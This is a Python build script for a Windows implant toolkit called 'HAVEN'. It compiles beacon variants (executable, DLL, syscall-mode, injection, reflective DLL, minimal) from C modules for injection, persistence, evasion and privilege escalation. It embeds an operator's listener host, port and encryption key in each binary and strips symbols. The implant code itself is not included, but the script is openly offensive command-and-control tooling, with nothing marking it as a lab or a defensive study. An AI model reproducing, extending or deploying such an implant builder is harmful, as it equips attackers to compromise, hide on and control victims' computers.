#!/usr/bin/env python3
"""
build.py — Windows Implant Builder
Compiles all variants with optimizations
"""

import os
import sys
import subprocess
import argparse
import shutil
from pathlib import Path

class WindowsBuilder:
    def __init__(self):
        self.source_dir = Path(__file__).parent
        self.output_dir = self.source_dir / "dist"
        self.output_dir.mkdir(exist_ok=True)
        
        # Compiler configurations
        self.variants = {
            "exe": {
                "compiler": "x86_64-w64-mingw32-gcc",
                "files": ["beacon.c", "syscalls.c", "injection.c", 
                         "persistence.c", "evasion.c", "privilege.c", "network.c"],
                "flags": ["-O2", "-s", "-static", "-mwindows", "-D_WIN32_WINNT=0x0601"],
                "libraries": ["wininet", "ws2_32", "advapi32", "crypt32", 
                            "shlwapi", "wtsapi32", "userenv"],
                "output": "beacon.exe"
            },
            "dll": {
                "compiler": "x86_64-w64-mingw32-gcc",
                "files": ["beacon.c"],
                "flags": ["-O2", "-s", "-shared", "-D_WIN32_WINNT=0x0601"],
                "libraries": ["wininet", "ws2_32", "advapi32", "crypt32"],
                "output": "beacon.dll"
            },
            "syscall": {
                "compiler": "x86_64-w64-mingw32-gcc",
                "files": ["beacon.c", "syscalls.c"],
                "flags": ["-O2", "-s", "-static", "-mwindows", "-DSYSCALL_MODE",
                         "-D_WIN32_WINNT=0x0601"],
                "libraries": ["wininet", "ws2_32", "advapi32", "crypt32"],
                "output": "beacon_syscall.exe"
            },
            "inject": {
                "compiler": "x86_64-w64-mingw32-gcc",
                "files": ["beacon.c", "injection.c"],
                "flags": ["-O2", "-s", "-static", "-mwindows", "-DINJECT_MODE",
                         "-D_WIN32_WINNT=0x0601"],
                "libraries": ["wininet", "ws2_32", "advapi32", "crypt32"],
                "output": "beacon_inject.exe"
            },
            "reflective": {
                "compiler": "x86_64-w64-mingw32-gcc",
                "files": ["beacon.c", "injection.c"],
                "flags": ["-O2", "-s", "-shared", "-DREFLECTIVE_MODE",
                         "-D_WIN32_WINNT=0x0601"],
                "libraries": ["wininet", "ws2_32", "advapi32", "crypt32"],
                "output": "beacon_reflective.dll"
            },
            "minimal": {
                "compiler": "x86_64-w64-mingw32-gcc",
                "files": ["beacon.c"],
                "flags": ["-O3", "-s", "-static", "-mwindows", "-DMINIMAL_MODE",
                         "-flto", "-D_WIN32_WINNT=0x0601"],
                "libraries": ["wininet", "ws2_32", "advapi32", "crypt32"],
                "output": "beacon_minimal.exe"
            }
        }
    
    def build(self, variant: str, lhost: str = "0.0.0.0", lport: int = 80,
              encryption: str = "aes", key: str = "0xAA") -> bool:
        """Build a specific variant"""
        if variant not in self.variants:
            print(f"Unknown variant: {variant}")
            print(f"Available: {', '.join(self.variants.keys())}")
            return False
        
        config = self.variants[variant]
        
        # Check compiler
        if not shutil.which(config["compiler"]):
            print(f"[!] Compiler not found: {config['compiler']}")
            print("    Install mingw-w64: apt-get install mingw-w64")
            return False
        
        # Build source files list
        sources = [str(self.source_dir / f) for f in config["files"]]
        
        # Check sources exist
        for src in sources:
            if not os.path.exists(src):
                print(f"[!] Source not found: {src}")
                return False
        
        # Build defines
        defines = [
            f"-D\"SERVER={lhost}\"",
            f"-D\"PORT={lport}\"",
            f"-D\"ENCRYPTION={encryption}\"",
        ]
        if key:
            defines.append(f"-D\"ENCRYPTION_KEY={key}\"")
        
        # Build command
        cmd = [
            config["compiler"],
            *sources,
            "-o", str(self.output_dir / config["output"]),
            *config["flags"],
            *defines,
            "-I", str(self.source_dir),
        ]
        
        # Add libraries
        for lib in config["libraries"]:
            cmd.append(f"-l{lib}")
        
        print(f"[*] Building {variant}...")
        print(f"    Command: {' '.join(cmd)}")
        
        try:
            result = subprocess.run(cmd, capture_output=True, text=True, check=False)
            
            if result.returncode == 0:
                output_path = self.output_dir / config["output"]
                if output_path.exists():
                    size = output_path.stat().st_size
                    print(f"[+] Build successful: {output_path} ({size:,} bytes)")
                    
                    # Strip debug symbols
                    subprocess.run(["strip", str(output_path)], capture_output=True, check=False)
                    return True
                else:
                    print(f"[-] Build failed: no output file")
                    return False
            else:
                print(f"[-] Build failed:\n{result.stderr}")
                return False
                
        except Exception as e:
            print(f"[-] Build error: {e}")
            return False
    
    def build_all(self, lhost: str = "0.0.0.0", lport: int = 80) -> bool:
        """Build all variants"""
        success = True
        for variant in self.variants:
            if not self.build(variant, lhost, lport):
                success = False
        return success
    
    def clean(self):
        """Clean build artifacts"""
        if self.output_dir.exists():
            shutil.rmtree(self.output_dir)
        self.output_dir.mkdir(exist_ok=True)
        print("[+] Cleaned build directory")

def main():
    parser = argparse.ArgumentParser(description="HAVEN Windows Implant Builder")
    parser.add_argument("--lhost", default="127.0.0.1", help="Listener host")
    parser.add_argument("--lport", type=int, default=80, help="Listener port")
    parser.add_argument("--variant", default="all", 
                       help="Build variant (exe, dll, syscall, inject, reflective, minimal, all)")
    parser.add_argument("--encryption", default="aes", 
                       help="Encryption type (aes, xor, rc4, chacha)")
    parser.add_argument("--key", default="0xAA", help="Encryption key")
    parser.add_argument("--clean", action="store_true", help="Clean build directory")
    
    args = parser.parse_args()
    
    builder = WindowsBuilder()
    
    if args.clean:
        builder.clean()
        return
    
    if args.variant == "all":
        builder.build_all(args.lhost, args.lport)
    else:
        builder.build(args.variant, args.lhost, args.lport, args.encryption, args.key)
    
    print("\n[*] Build complete! Output in: implant/windows/dist/")
    for f in builder.output_dir.iterdir():
        if f.is_file():
            print(f"    {f.name} ({f.stat().st_size:,} bytes)")

if __name__ == "__main__":
    main()
